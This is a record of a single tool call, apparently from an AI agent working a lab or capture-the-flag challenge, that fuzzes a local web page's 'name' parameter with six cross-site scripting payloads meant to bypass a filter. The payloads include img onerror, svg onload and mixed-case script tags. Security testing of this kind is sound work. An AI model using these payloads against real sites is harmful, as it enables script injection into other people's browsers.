# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"keyword":"XSS","max-body-size":2048,"max-requests":6,"method":"GET","query":{"name":"{{params(p)}}"},"url":"http://127.0.0.1:32922/page","variables":{"p":["\u003cimg src=x onerror=alert('XSS')\u003e","\"\u003e\u003csvg onload=alert('XSS')\u003e","\u003cScRiPt\u003ealert('XSS')\u003c/sCrIpT\u003e","\u003cdetails open ontoggle=alert('XSS')\u003e","\u003cbody onload=alert('XSS')\u003e","\u003csvg/onload=alert('XSS')\u003e"]}},"identifier":"batch_xss_filter_bypass"}
```

